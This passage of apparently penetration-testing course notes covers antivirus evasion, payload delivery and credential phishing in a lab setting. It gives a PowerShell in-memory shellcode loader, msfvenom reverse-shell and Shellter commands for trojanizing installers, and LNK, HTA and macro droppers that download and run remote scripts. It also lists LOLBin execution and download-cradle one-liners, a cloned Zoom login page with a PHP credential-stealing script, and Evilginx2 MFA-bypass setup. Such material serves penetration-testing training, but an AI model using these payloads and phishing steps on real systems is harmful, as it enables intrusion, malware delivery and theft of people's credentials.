 └── Crypter
```

→ On-Disk Evasion and In-Memory Evasion

#### 14.5.2.2 In-Memory Evasion

```
In Memory
 ↓
Execution method:
 ├── Injection
 ├── Reflective DLL
 ├── Hollowing
 └── PowerShell reflection
```

→ In-Memory Execution

---

### 14.5.3 Payload Creation Path

```
No file?
 ↓
Generate payload
```

```
Payload type?
 ├── EXE → msfvenom
 ├── PowerShell → reflection
 └── Shellcode → advanced
```

→ In-Memory Execution

---

### 14.5.4 Delivery

```
Payload ready
 ↓
Delivery method
 ├── FTP
 ├── Web
 └── Manual execution
```

---

### 14.5.5 Execution

```
Execution blocked?
 ├── Yes → Execution Policy bypass
 └── No → Run
```

→ Execution Policy

---

### 14.5.6 AV Evasion (Advanced Tools)

```
Still detected?
 ↓
Use tools
 ├── Shellter
 ├── Veil
 ├── Donut
```

→ Shellter

---

### 14.5.7 Shellter Path (EXE Injection)

```
Have legit EXE?
 ├── Yes
 │    ↓
 │  Inject payload → Shellter
 └── No → Use msfvenom
```

---

### 14.5.8 Final Execution Flow

```
Run file
 ↓
Connection?
 ├── Yes → Shell gained
 └── No → Debug / Change payload
```

---


## 14.6 In-Memory Execution

```powershell

$code = '
[DllImport("kernel32.dll")]
public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

[DllImport("kernel32.dll")]
public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

[DllImport("msvcrt.dll")]
public static extern IntPtr memset(IntPtr dest, uint src, uint count);';

<place shellcode here>

```

```cmd
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.10.10 LPORT=443 -f psh-reflection
```

| Stage | What is being done?         | The tool/concept used              | The purpose of this step                                            |
| ----- | ---------------------------- | -------------------------------------- | -------------------------------------------------------- |
| 1     | Payload production                  | `msfvenom`                             | Building the payload to be executed later                 |
| 2     | Convert shellcode to text       | **Base64 encoding**                    | Binary payload can be inserted into PowerShell script |
| 3     | Putting the payload in the script | PowerShell script                      | Prepare the script to run                             |
| 4     | memory allocation            | `VirtualAlloc` or similar method            | Taking part of the RAM to place the payload                 |
| 5     | Convert Base64 text to bytes     | **Base64 decoding**                    | Convert text string to actual shellcode bytes              |
| 6     | Copy payload to RAM      | Functions like `memset` or similar methods   | Transferring the payload bytes to the allocated memory      |
| 7     | Dynamic assembly construction           | **.NET Reflection / Dynamic Assembly** | Create a method that can execute the payload                 |
| 8     | Execution of payload                | Thread / method execution              | Start executing code in memory                                   |

```poweshell

$code = '
[DllImport("kernel32.dll")]
public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

[DllImport("kernel32.dll")]
public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

[DllImport("msvcrt.dll")]
public static extern IntPtr memset(IntPtr dest, uint src, uint count);';

function xf {
        Param ($nfCl, $vf)
        $uaQP = ([AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.GlobalAssemblyCache -And $_.Location.Split('\\')[-1].Equals('System.dll') }).GetType('Microsoft.Win32.UnsafeNativeMethods')

        return $uaQP.GetMethod('GetProcAddress', [Type[]]@([System.Runtime.InteropServices.HandleRef], [String])).Invoke($null, @([System.Runtime.InteropServices.HandleRef](New-Object System.Runtime.InteropServices.HandleRef((New-Object IntPtr), ($uaQP.GetMethod('GetModuleHandle')).Invoke($null, @($nfCl)))), $vf))
}

function xb {
        Param (
                [Parameter(Position = 0, Mandatory = $True)] [Type[]] $jGN_b,
                [Parameter(Position = 1)] [Type] $hh = [Void]
        )
...

```


| Type of change                      | Does msfvenom do? | Explanation                                                                                            |
| ------------------------------ | -------------------------- | ------------------------------------------------------------------------------------------------ |
| Rename variables              | ✅ To some extent                   | In some formats such as `psh-reflection` or some encoders, variable names are randomly generated. |
| Renaming functions                | ✅ To some extent                   | In PowerShell reflection payloads, functions with random names are usually created.               |
| Delete or add comment      | ❌ No                       | msfvenom does not normally add or remove comments.                                                   |
| Changing the order of non-sensitive parts of the code | ❌ No                       | The overall structure of the script is fixed and msfvenom does not change it.                                    |
| Changing the way commands are written       | ❌ No                       | The script syntax is the same as the template payload.                                           |
| Creating different payload versions  | Yes                      | If you generate the payload again, some parts such as variable names or encoding may be different.    |



I'll analyze this Antivirus Evasion module and break down each scenario with all commands explained according to your requested structure.

---

## 14.7 Antivirus Evasion

---



### 14.7.1 Known vs Unknown Threats

**Scenario:** Introducing the concepts of known (with signature) and unknown (with ML) threats, introducing YARA and VirusTotal.

| Order | Machine/server | Description |
|-------|-----------|---------|
| *no order* | - | Theory part - introducing the concepts of signature-based detection and ML-based detection |

**Note:** This section is theoretical and does not have a specific order.

---

#### 14.7.1.1 AV Engines and Components

**Scenario:** Introduction of different antivirus components (File Engine, Memory Engine, Network Engine, Disassembler, Emulator, Browser Plugin, ML Engine).

| Order | Machine/server | Description |
|-------|-----------|---------|
| *no order* | - | Theory section - introduction of antivirus components |

**Note:** This section is theoretical and does not have a specific order.

---

#### 14.7.1.2 Detection Methods

**Scenario:** Showing the fragility of detection based on hash and comparing the hash of the file before and after changing one bit.

| Order | Machine/server | Description |
|-------|-----------|---------|
| `xxd -b malware.txt` | Kali | Show Binary Display the malware.txt file in binary format showing ASCII values |
| `sha256sum malware.txt` | Kali | Calculate the SHA-256 hash of the malware.txt file to generate the signature |
| `xxd -b malware.txt` | Kali | Redisplay the file after changing the letter "c" to "C" (changing one bit) |
| `sha256sum malware.txt` | Kali | Recalculating the hash after changing a bit (showing a complete hash change) |
| `msfvenom -p windows/shell_reverse_tcp LHOST=10.10.10.10 LPORT=443 -f exe > binary.exe` | Kali | Generating reverse shell malicious payload in EXE format with msfvenom |

**Result:** The hash of the file was completely changed by changing one bit, showing the fragility of hash-based detection.

---



#### 14.7.1.3 On-Disk Evasion (continued)

**Scenario:** Introduction of disk evasion techniques: Packers, Obfuscators, Crypters, Software Protectors.

| Order | Machine/server | Description |
|-------|-----------|---------|
| *no order* | - | Theory section - introducing on-disk evasion techniques |

**Note:** This section is theoretical and does not have a specific order.

---

#### 14.7.1.4 In-Memory Evasion (continued)

**Scenario:** Introduction of in-memory evasion techniques: Remote Process Memory Injection, Reflective DLL Injection, Process Hollowing, Inline Hooking.

| Order | Machine/server | Description |
|-------|-----------|---------|
| *no order* | - | Theory section - introducing in-memory evasion techniques |

**Note:** This section is theoretical and does not have a specific order.

---



#### 14.7.1.5 Testing for AV Evasion

**Scenario:** Introduce evasion testing best practices, introduce Kleenscan.com instead of VirusTotal, disable Automatic Sample Submission.

| Order | Machine/server | Description |
|-------|-----------|---------|
| *no order* | - | Theory section - introducing the best testing practices |

**Note:** This section is theoretical and does not have a specific order.

---

#### 14.7.1.6 Evading AV with Thread Injection

**Scenario:** Bypassing Avira antivirus using PowerShell in-memory injection to execute malicious payload.

| Order | Machine/server | Description |
|-------|-----------|---------|
| `msfvenom -p windows/shell_reverse_tcp LHOST=10.10.10.10 LPORT=443 -f psh-reflection` | Kali | Generation of PowerShell payload in psh-reflection format for in-memory injection |
| `Get-ExecutionPolicy -Scope CurrentUser` | Windows 11 (CLIENT01) | Checking the PowerShell script execution policy for the current user |
| `Set-ExecutionPolicy -ExecutionPolicy Unrestricted -Scope CurrentUser` | Windows 11 (CLIENT01) | Change the script execution policy to Unrestricted for the current user |
| `Get-ExecutionPolicy -Scope CurrentUser` | Windows 11 (CLIENT01) | Confirm the change of policy to Unrestricted |
| `nc -lvnp 443` | Kali | Setting up Netcat listener to receive reverse shell |
| `.\bypass.ps1` | Windows 11 (CLIENT01) | Running a malicious PowerShell script for in-memory injection |

**Result:** Reverse shell received, Avira bypassed.

---

#### 14.7.1.7 Automating the Process

**Scenario:** Using Shellter to automatically inject payload into legitimate EXE file (Spotify) and bypass Avira.

| Order | Machine/server | Description |
|-------|-----------|---------|
| `apt-cache search shellter` | Kali | Search for the Shellter package in the repository |
| `sudo apt install shellter` | Kali | Install Shellter |
| `sudo apt install wine` | Kali | Installing Wine to run Windows applications on Linux |
| `sudo dpkg --add-architecture i386 && apt-get update && apt-get install wine32` | Kali | Add i386 architecture and install wine32 to run 32-bit applications |
| `sudo apt install wine` | Kali (ARM) | Installing Wine on an ARM system |
| `sudo dpkg --add-architecture amd64` | Kali (ARM) | Add amd64 architecture on ARM |
| `sudo apt install -y qemu-user-static binfmt-support` | Kali (ARM) | Installing QEMU for emulation on ARM |
| `sudo apt-get update && apt-get install wine32` | Kali (ARM) | Update and install wine32 on ARM |
| `shellter` | Kali | Running Shellter under Wine |
| `msfconsole -x "use exploit/multi/handler;set payload windows/meterpreter/reverse_tcp;set LHOST 10.10.10.10;set LPORT 443;run;"` | Kali | Launch Metasploit handler to receive Meterpreter session |

**Result:** Payload injected into Spotify installer, Avira did not detect it, Meterpreter session established.

---

## 14.8 Table of supplementary tips and methods

| Section    | Tip/method                              | Description                                                                                                              |
| ------ | ------------------------------------- | -------------------------------------------------------------------------------------------------------------------- |
| 15.1.1 | YARA                                  | An open source signature language for querying VirusTotal and creating malware signatures                                                  |
| 15.1.1 | VirusTotal                            | Malware search engine that scans files against multiple AVs (hash and file are made public)                                |
| 15.1.1 | EDR (Endpoint Detection and Response) | Advanced solution for generating security telemetry and sending to SIEM                                                           |
| 15.1.2 | File Engine                           | File scanning engine (scheduled and real-time)                                                                          |
| 15.1.2 | Memory Engine                         | Process memory inspection engine to find binary signatures or suspicious API calls                                           |
| 15.1.2 | Network Engine                        | Network traffic inspection engine to block communication with C2                                                                |
| 15.1.2 | Disassembler                          | Machine code to assembly conversion engine to identify encryption/decryption routine                                              |
| 15.1.2 | Emulator/Sandbox                      | Isolated environment for safe execution of malware and behavior analysis                                                                  |
| 15.1.2 | Browser Plugin                        | Browser plugin for better visibility in malicious content inside the browser sandbox                                                |
| 15.1.3 | Signature-based Detection             | Detection based on known signature (hash, binary, string)                                                                  |
| 15.1.3 | Heuristic-based Detection             | Detection based on rules and algorithms to find malicious patterns                                                           |
| 15.1.3 | Behavioral Detection                  | Diagnosis based on behavior analysis in sandbox/emulator                                                                        |
| 15.1.3 | Machine Learning Detection            | Diagnosis based on ML algorithms (client ML engine + cloud ML engine)                                                   |
| 15.2.1 | Packers                               | Compression tools that generate a new executable with a different hash                                                  |
| 15.2.1 | Obfuscators                           | Code modification tools to make reverse-engineering harder                                                               |
| 15.2.1 | Crypters                              | Executable encryption software with decryption stub                                                                    |
| 15.2.1 | The Enigma Protector                  | Commercial tool for AV bypass                                                                                           |
| 15.2.2 | Remote Process Memory Injection       | Payload injection to another process with Windows APIs (OpenProcess, VirtualAllocEx, WriteProcessMemory, CreateRemoteThread) |
| 15.2.2 | Reflective DLL Injection              | Load DLL from memory without using LoadLibrary                                                                    |
| 15.2.2 | Process Hollowing                     | Run non-malicious process in suspended mode, replace with malicious image, resume                                    |
| 15.2.2 | Inline Hooking                        | Changing memory to redirect function execution to malicious code                                                                 |
| 15.2.2 | Rootkits                              | Stealthy malware with persistent access via hook in user space, kernel, boot or hypervisor                         |
| 15.3.1 | Kleenscan.com                         | Alternative to VirusTotal that claims not to disclose sample to third parties (4 free scans per day)                       |
| 15.3.1 | Automatic Sample Submission           | Windows Defender ability to automatically send sample to cloud ML (must be disabled in testing)                               |
| 15.3.1 | Windows Defender cloud protection     | Requires internet, may be disabled on internal servers                                                         |
| 15.3.2 | VirtualAlloc                          | API to allocate memory in PowerShell script                                                                   |
| 15.3.2 | CreateThread                          | API to create an execution thread in a PowerShell script                                                                     |
| 15.3.2 | memset                                | API for writing data to allocated memory in PowerShell script                                                      |
| 15.3.2 | psh-reflection                        | msfvenom format for generating PowerShell script with random variable names                                                  |
| 15.3.2 | Execution Policy                      | Limit PowerShell to execute scripts (changeable with Set-ExecutionPolicy)                                         |
| 15.3.2 | -ExecutionPolicy Bypass               | flag to bypass execution policy in script execution                                                              |
| 15.3.3 | Auto Mode vs Manual Mode              | Shellter performs injection automatically in Auto Mode, we have more control in Manual Mode                    |
| 15.3.3 | Stealth Mode                          | Shellter option to restore execution flow after executing payload (avoid suspicion)                            |
| 15.3.3 | Import Address Table (IAT)            | The table Shellter uses to find memory allocation functions                                            |
| 15.3.3 | Meterpreter                           | Advanced Metasploit payload with more features than simple reverse shell                                                 |




- **Secure Shell (SSH)**
- **Remote Desktop Protocol (RDP)**
- **Virtual Network Computing (VNC)**

- **Brute Force Attack**
- **Dictionary Attack**
- **Password Spraying**

```
Start
 ↓
Nmap
 ↓
Service?
 ├── SSH → Hydra
 ├── RDP → Hydra / xfreerdp
 ├── SMB → enum + relay + pth
 └── HTTP → brute / web vuln
 ↓
Login success?
 ├── No → brute / spray
 └── Yes
      ↓
   Find creds
      ↓
   Found?
   ├── Password → Login
   ├── Hash → PtH
   └── Nothing
        ↓
     Mimikatz
        ↓
     Credential Guard?
     ├── OFF → dump hash → PtH
     └── ON → memssp → wait → plaintext

```

Start
 ↓
[Nmap](#nmap)
 ↓
Service?
 ├── SSH → [Hydra](#attacking-network-services-logins)
 ├── RDP → [Hydra](#attacking-network-services-logins) / [xfreerdp](#rdp)
 ├── SMB → [enum](#smb) + [relay](#relaying-net-ntlmv2) + [PtH](#passing-ntlm)
 └── HTTP → [brute](#attacking-network-services-logins) / [web vuln](#attacking-network-services-logins)
 ↓
Login success?
 ├── No → [brute / spray](#attacking-network-services-logins)
 └── Yes
      ↓
   Find creds
      ↓
   Found?
   ├── Password → [Login](#rdp)
   ├── Hash → [PtH](#passing-ntlm)
   └── Nothing
        ↓
     [Mimikatz](#mimikatz)
        ↓
     Credential Guard?
     ├── OFF → [dump hash](#cracking-ntlm) → [PtH](#passing-ntlm)
     └── ON → [memssp](#mimikatz) → wait → [plaintext](#mimikatz)
---

## 14.9 Execution Policy

| Mode         | Meaning                               |
| ------------ | ---------------------------------- |
| Restricted   | No script is executed          |
| RemoteSigned | Only valid scripts will be executed |
| Unrestricted | All scripts can be executed |
| Bypass       | Runs without any checks         |

| Order                                                                  | What does it do?            | Explanation                                                                                   |
| ---------------------------------------------------------------------- | ------------------------------- | --------------------------------------------------------------------------------------- |
| `Get-ExecutionPolicy -Scope CurrentUser`                               | View Execution Policy         | Indicates whether the current user is allowed to run PowerShell scripts                 |
| `Set-ExecutionPolicy -ExecutionPolicy Unrestricted -Scope CurrentUser` | Change Execution Policy          | Allows the current user to run all PowerShell scripts                          |
| `Get-ExecutionPolicy -Scope CurrentUser`                               | Review Policy again             | It is used after changing the policy to make sure the change is applied                         |
| `powershell -ExecutionPolicy Bypass -File bypass.ps1`                  | Run the script by bypassing the policy | It just ignores the policy when running this script without changing system settings |

### 14.9.1 GPO

| Method                                               | Meaning                                                                                |
| ------------------------------------------------- | ----------------------------------------------------------------------------------- |
| **Policy change by admin**                       | Admin allows script execution with GPO or system settings                         |
| **Signed code (Signed Script)**                   | The script is signed with a valid certificate to be executed under policies such as `AllSigned` |
| **Unblock-File**                                  | If the file comes from the internet and is blocked, the block tag will be removed from it              |
| **Set `CurrentUser` or `Process` as authorized** | On the lab/personal system, the authorized user himself changes the policy                    |
| **Using organizational deployment tools**              | The script is executed from authorized paths such as Intune/SCCM/Enterprise Management                  |
| **Exception request from SecOps / IT team**             | For authorized penetration testing, the security team temporarily allows execution                             |

## 14.10 Shellter

install:

```cmd
sudo apt install shellter
```
```cmd
sudo apt install wine
```

### 14.10.1 32-bit Wine setup
```cmd
sudo dpkg --add-architecture i386 && apt-get update &&
apt-get install wine32
```
	ARM processor:
```cmd
sudo apt install wine
sudo dpkg --add-architecture amd64
sudo  apt install -y qemu-user-static binfmt-support
sudo apt-get update && apt-get install wine32
```

hint: use (meterpreter reverse shell) or (meterpreter_reverse_tcp)

Metasploit

#### 14.10.1.1 cheat code
```cmd
msfvenom -p windows/meterpreter/reverse_tcp LHOST=tun0 LPORT=21 EXITFUNC=thread -f raw > payload.bin
```

```cmd
shellter -f putty.exe -p payload.bin --encode --handler iat --polyIAT --polyDecoder
```

```cmd
msfconsole -x "use exploit/multi/handler;set payload windows/meterpreter/reverse_tcp;set LHOST 10.10.10.10;set LPORT 443;run;"
```
##### 14.10.1.1.1 hint: When does it not need to be rerun?
If the payload has **persistence**.

For example:
- registry persistence
- startup persistence
- service persistence

## 14.11 Payload Delivery Matrix (Client-Side)

| Format | Required implementation | Advantage | Diagnosis criteria |
|---|---|---|---|
| `.exe` | Double-click | simple | AV/EDR |
| `.dll` | `rundll32`, Hijack | more secret | DLL signing |
| `.hta` | `mshta` | Script + HTML | Application Whitelisting |
| `.lnk` | Double-click | Hidden PowerShell target | MOTW |
| `.iso`/`.img` | Mount + run | Bypassing MOTW | Mark-of-the-Web will be removed |
| `.vhd`/`.vhdx` | Mount | Similar to ISO | |
| `.library-ms` | Double-click | Implementation of WebDAV | |
| `.one` (OneNote) | Double-click | Script embedding | |
| `.docm`/`.xlsm` | Enable Content | macro | Macro Security |
| `.svg` | Open in browser | XSS/Data | |
| `.js`/`.jse` | `wscript` | LOLBin | |
| `.wsf` | `wscript` | Combination of multiple languages | |
| `.sct` | `regsvr32` | Scriptlet | |
| `.appinstaller` | Click | Install AppX | |
| `.msi` | `msiexec` | SYSTEM execution | |

```powershell
# LNK → Hidden PowerShell (built with PowerShell)
$ws = New-Object -ComObject WScript.Shell
$sc = $ws.CreateShortcut("C:\Temp\Invoice.lnk")
$sc.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$sc.Arguments = "-NoP -NonI -W Hidden -Exec Bypass -c ""IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5/a.ps1')"""
$sc.IconLocation = "C:\Windows\System32\shell32.dll,70"
$sc.Save()
```

```powershell
# Simple HTA
<html><head><script language="VBScript">
Set objShell = CreateObject("WScript.Shell")
objShell.Run "powershell -NoP -W Hidden -c ""IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5/a.ps1')"""
</script></head><body>Loading...</body></html>
```

```vb
' Word macro — AutoOpen
Sub AutoOpen()
    Dim x As Object
    Set x = CreateObject("WScript.Shell")
    x.Run "powershell -NoP -W Hidden -c ""IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5/a.ps1')"""
End Sub
```

```bash
# ISO with LNK file (on Kali)
mkdir -p iso_root
cp invoice.lnk iso_root/
genisoimage -o invoice.iso -J -R iso_root/
# OneNote: Embed file/script on page
# Library-ms + WebDAV: The classic way to bypass Mark-of-the-Web
```

## 14.12 Bypass Execution Policy and AppLocker

```powershell
# Execution Policy
powershell -Exec Bypass -File a.ps1
powershell -Command "Set-ExecutionPolicy Bypass -Scope Process -Force; .\a.ps1"
Get-ExecutionPolicy -List
# Review AppLocker
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
# Common allowed paths: C:\Windows\Temp, C:\ProgramData, %USERPROFILE%\AppData
```

```text
# LOLBins to run the code
mshta http://host/a.hta
rundll32 javascript:"\..\mshtml,RunHTMLApplication ";...
regsvr32 /s /n /u /i:http://host/a.sct scrobj.dll
wmic process call create "powershell -enc ..."
msiexec /q /i http://host/a.msi
installutil.exe /logfile= /LogToConsole=false /U a.exe
cmstp.exe /s a.inf
```

## 14.13 Bypassing MOTW and AV — practical tips

```text
□ Put the file in ISO/VHD (MOTW does not apply to image content)
□ Use script formats with LOLBin (HTA/SCT/JS)
□ Execute payload in memory (IEX, Assembly.Load, Donut)
□ valid digital signature (in the test environment with your own certificate)
□ Packer/Encoder: Shellter, Veil, Donut, Nimcrypt2
□ Check before delivery: local antivirus + online sandbox
```

```bash
# Diagnostic test (only in authorized environment)
curl -F "file=@payload.exe" https://www.virustotal.com/api/v3/files -H "x-apikey: $VT_KEY"
# or internal sandbox
cuckoo submit payload.exe
```

**Rule:** Delivery is part of the chain, not the whole. Before sending, make sure that the Listener is active, the network exit is tested and the return path (Cleanup) is specified.

## 14.14 Variety of download and execution methods (Download Cradles)

| # | Method | Sample | Feature |
|---|---|---|---|
| 1 | Classic WebClient | `IEX (New-Object Net.WebClient).DownloadString('http://$LHOST/a.ps1')` | The simplest, most widely used |
| 2 | Invoke-WebRequest | `IEX (iwr 'http://$LHOST/a.ps1' -UseBasicParsing)` | PowerShell 3+ |
| 3 | IE hidden COM | `$ie=New-Object -ComObject InternetExplorer.Application; $ie.Visible=$false; ...` | No windows, old |
| 4 | XMLHTTP | `$h=New-Object -ComObject Msxml2.XMLHTTP; $h.open('GET','http://$LHOST/a.ps1',$false); $h.send(); IEX $h.responseText` | style |
| 5 | WinHTTP | `$h=New-Object -ComObject WinHttp.WinHttpRequest.5.1; ...` | It does not go through the proxy |
| 6 | BITS | `Start-BitsTransfer -Source http://$LHOST/a.exe -Destination C:\Temp\a.exe` | Writes to disk |
| 7 | DNS TXT | `$r=Resolve-DnsName -Type TXT a.$DOMAIN; IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($r[0].Strings)))` | No HTTP traffic |
| 8 | XML from URL | `$x=New-Object Xml.XmlDocument; $x.Load('http://$LHOST/a.xml'); $x.command.a.execute \| iex` | Hiding in XML format |

```powershell
# 1. WebClient — Run in memory
IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5/a.ps1')

# 2. Invoke-WebRequest (PowerShell 3+)
IEX (Invoke-WebRequest -Uri 'http://10.10.14.5/a.ps1' -UseBasicParsing).Content

# 3. IE hidden COM (no windows)
$ie = New-Object -ComObject InternetExplorer.Application
$ie.Visible = $false
$ie.Navigate('http://10.10.14.5/a.ps1')
while ($ie.Busy) { Start-Sleep -m 100 }
IEX $ie.Document.body.innerText
$ie.Quit()

# 4. Msxml2.XMLHTTP
$h = New-Object -ComObject Msxml2.XMLHTTP
$h.open('GET','http://10.10.14.5/a.ps1',$false); $h.send(); IEX $h.responseText

# 5. WinHttp (non-proxy-aware)
$h = New-Object -ComObject WinHttp.WinHttpRequest.5.1
$h.open('GET','http://10.10.14.5/a.ps1',$false); $h.send(); IEX $h.responseText

# 6. BITS (on disk)
Start-BitsTransfer -Source 'http://10.10.14.5/a.exe' -Destination "$env:TEMP\a.exe"

# 8. XML from URL
$xml = New-Object System.Xml.XmlDocument
$xml.Load('http://10.10.14.5/a.xml')
$xml.command.a.execute | IEX
```

```text
# When which method?
- Environment with Proxy → WebClient/Invoke-WebRequest (proxy-aware)
- "DownloadString" string filter → iwr or COM (different string)
- Sensitive HTTP logs → DNS TXT or XML from URL
- Unable to write to disk → In-memory methods
- Need to download bulk/Resume → BITS
```

**Note:** Each method leaves a different effect in the log (4688/4104/PowerShell ScriptBlock); To test the effectiveness of EDR, adapt the method to the log level of the target environment.


# 15. Phishing and Credential Harvesting

## 15.1 Phishing Basics

---

### 15.1.1 Phishing 101

**Scenario:** Introducing the basic concepts of phishing, types of attacks (email, SMS, voice call) and the use of artificial intelligence and social engineering.



---

### 15.1.2 Payloads, Misdirection, and Speedbumps

**Scenario:** Investigate defense mechanisms such as email filters, malicious office macros, malicious files, malicious links, and MFA bypass methods.



---

### 15.1.3 Hands-On Credential Phishing

**Scenario:** A fully operational phishing campaign to steal user credentials by cloning the Zoom login page and sending phishing emails through a compromised helpdesk account.

---

#### 15.1.3.1 Creating a Zoom Credential Phishing Pretext

| Order | Description | Machine/server | Purpose |
|-------|---------|-----------|-----|


**Note:** In this section, ChatGPT is used to generate email text:
- **Prompt:** "Looking at the following email: [Original email text] Write another email in the same style as this, and include a reminder for employees to login to Zoom. Include a hyperlink that can be clicked and directs people to the appropriate page."

---

#### 15.1.3.2 Cloning a Legitimate Website

| Command                                                                           | Description                                          | Machine/server            | Purpose                                    |
| --------------------------------------------------------------------------------- | ------------------------------------------------ | --------------------- | -------------------------------------- |
| `mkdir ZoomSignin`                                                                | Creating a folder to store cloned page files      | Kali Linux (Attacker) | Create working directory                   |
| `cd ZoomSignin`                                                                   | Enter the created folder                           | Kali Linux (Attacker) | Change path to the project directory          |
| `wget -E -k -K -p -e robots=off -H -Dzoom.us -nd "https://zoom.us/signin#/login"` | Full download of Zoom login page with all assets     | Kali Linux (Attacker) | Clone the Zoom homepage with all resources |
| `ls -al`                                                                          | List downloaded files                    | Kali Linux (Attacker) | Check received files                 |
| `sudo python -m http.server 80`                                                   | Setting up a local HTTP server to test the cloned page | Kali Linux (Attacker) | View and test the cloned page in the browser   |

**Description of wget flags:**
- `-E`: Change file extension based on MIME type
- `-k`: Convert links to local versions
- `-K`: Save the original file with the extension .orig
- `-p`: Download all necessary files to display the page
- `-e robots=off`: Ignore robots.txt restriction
- `-H`: download from foreign hosts
- `-Dzoom.us`: Restrict to zoom.us domain
- `-nd`: Save all files in one level (flat structure) without subfolders

---

#### 15.1.3.3 Cleaning Up the Clone

| Command            | Description                                        | Machine/server            | Purpose                                      |
| ------------------ | ---------------------------------------------- | --------------------- | ---------------------------------------- |
| `grep "OWASP" *`   | Search for the file containing the OWASP CSRFGuard code            | Kali Linux (Attacker) | Find the file that generated the security alert       |
| `grep "csrf_js" *` | Find files that call csrf_js | Kali Linux (Attacker) | Identify the HTML file containing the CSRFGuard script |

**Note:** The `cp -f signin.html signin_orig.html` command is mentioned in this section, but it is executed in the cloning section of the site.

---

#### 15.1.3.4 Injecting Malicious Elements in the Clone

| Command                              | Description                                        | Machine/server            | Purpose                                        |
| ------------------------------------ | ---------------------------------------------- | --------------------- | ------------------------------------------ |
| `mv -f * /var/www/html`              | Move all cloned files to Apache web root | Kali Linux (Attacker) | Moving files to the main server               |
| `systemctl start apache2`            | Start the Apache server                         | Kali Linux (Attacker) | Enabling the web server to host the phishing page |
| `cd /var/www/html`                   | Enter the root web directory                       | Kali Linux (Attacker) | Change the path to the location of the server files            |
| `cp -f signin.html signin_orig.html` | Back up the original file                 | Kali Linux (Attacker) | Save a copy of the main page before changes      |
| `sudo echo "" > credentials.txt`     | Create an empty file to store credentials       | Kali Linux (Attacker) | Create destination file for stolen data      |
| `sudo chmod 777 custom_login.php`    | Grant full access to the PHP file                  | Kali Linux (Attacker) | Ensure writeability in PHP file        |
| `sudo chmod 777 credentials.txt`     | Grant full access to credentials file        | Kali Linux (Attacker) | Ensuring the ability to write to the log file        |
| `cat credentials.txt`                | Display the contents of the credentials file                | Kali Linux (Attacker) | Check for stolen credentials              |

**ChatGPT commands used in this section:**

| Prompt ChatGPT | Purpose |
|---------------|-----|
| "Modify the code above and do the following: - Adjust the form to not overlap with the image. - Below the 'Sign In' button, add the text..." | Modifying the style and adding realistic elements |
| "Write two div tags, one should be positioned to the left and contain this image... The second div tag should be a login form..." | Creating a login form and the image on the left |
| "Help me write the custom_login.php file, it should first capture the email and password and then write them to a file called 'credentials.txt'..." | Generating PHP code to steal and store credentials |

**Generated PHP code (custom_login.php):**
```php
<?php
if (isset($_POST['email']) && isset($_POST['password'])) {
    $email = $_POST['email'];
    $password = $_POST['password'];
    $file = 'credentials.txt';
    $data = "Email: " . $email . "\nPassword: " . $password . "\n\n";
    if (file_put_contents($file, $data, FILE_APPEND | LOCK_EX) === false) {
        echo "Error writing to file.";
        exit();
    }
    header('Location: https://zoom.us/signin#/login');
    exit();
} else {
    echo "Please ensure both email and password are provided.";
}
?>
```

---

#### 15.1.3.5 Crafting the Phishing email

| Command               | Description                       | Machine/server            | Purpose                       |
| --------------------- | ----------------------------- | --------------------- | ------------------------- |
| `cat credentials.txt` | Show stolen credentials | Kali Linux (Attacker) | Confirming the success of the phishing campaign |

**Note:** This part is mainly done through the webmail interface (Roundcube):
- Access to `http://10.10.10.10/mail/` (MAILER VM)
- Login with `helpdesk@mail.corp.com` / `Helpdesk@Password2024`
- Sending phishing emails to sales
- Login as victim: `j.smith.sales@mail.corp.com` / `W00tw00t!!`

---

## 15.2 Advanced Credential Phishing with Evilginx2

**Scenario:** Launching an advanced phishing campaign using Evilginx2, a MITM (Man-in-the-Middle) tool. Unlike the simple clone, this tool provides the victim's session to the attacker after login and is able to bypass MFA.

---

### 15.2.1 Prerequisites Installation and System Configuration

| Command                                                          | Description                                 | Machine/server            | Purpose                                    |
| ---------------------------------------------------------------- | --------------------------------------- | --------------------- | -------------------------------------- |
| `sudo apt update && sudo apt upgrade -y`                         | Update package list and system upgrade | Kali Linux (Attacker) | Preparing the system for installation              |
| `sudo apt install -y git golang-go make`                         | Install the compilation prerequisites                 | Kali Linux (Attacker) | Installing Git, Go and Make to build Evilginx  |
| `sudo sysctl -w net.ipv4.ip_forward=1`                           | Temporary enable IP Forwarding for IPv4  | Kali Linux (Attacker) | Allow routing of packets between interfaces |
| `sudo sysctl -w net.ipv6.conf.all.forwarding=1`                  | Temporary enable IP Forwarding for IPv6  | Kali Linux (Attacker) | Allow routing of IPv6 packets           |
| `echo 'net.ipv4.ip_forward = 1' \| sudo tee -a /etc/sysctl.conf` | Permanent storage of IP Forwarding settings       | Kali Linux (Attacker) | Survival of settings after reboot               |

**Additional details:**
- `sysctl`: Linux kernel parameters management tool
- `-w`: (write) parameter value setting
- `net.ipv4.ip_forward`: Kernel parameter for forwarding IP packets
- `=1`: enable (default value 0 means disabled)
- `tee -a`: Add to file without deleting previous content

---

### 15.2.2 Cloning and Building Evilginx2

| Command                                               | Description                            | Machine/server            | Purpose                     |
| ----------------------------------------------------- | ---------------------------------- | --------------------- | ----------------------- |
| `git clone https://github.com/kgretzky/evilginx2.git` | Clone the Evilginx2 repository from GitHub | Kali Linux (Attacker) | Get the source code          |
| `cd evilginx2`                                        | Enter the project directory            | Kali Linux (Attacker) | Change the path to compile |
| `make`                                                | Compile the project                      | Kali Linux (Attacker) | Build binary from source code  |

---

### 15.2.3 Installation and Directory Setup

| Command                                         | Description                      | Machine/server            | Purpose                                 |
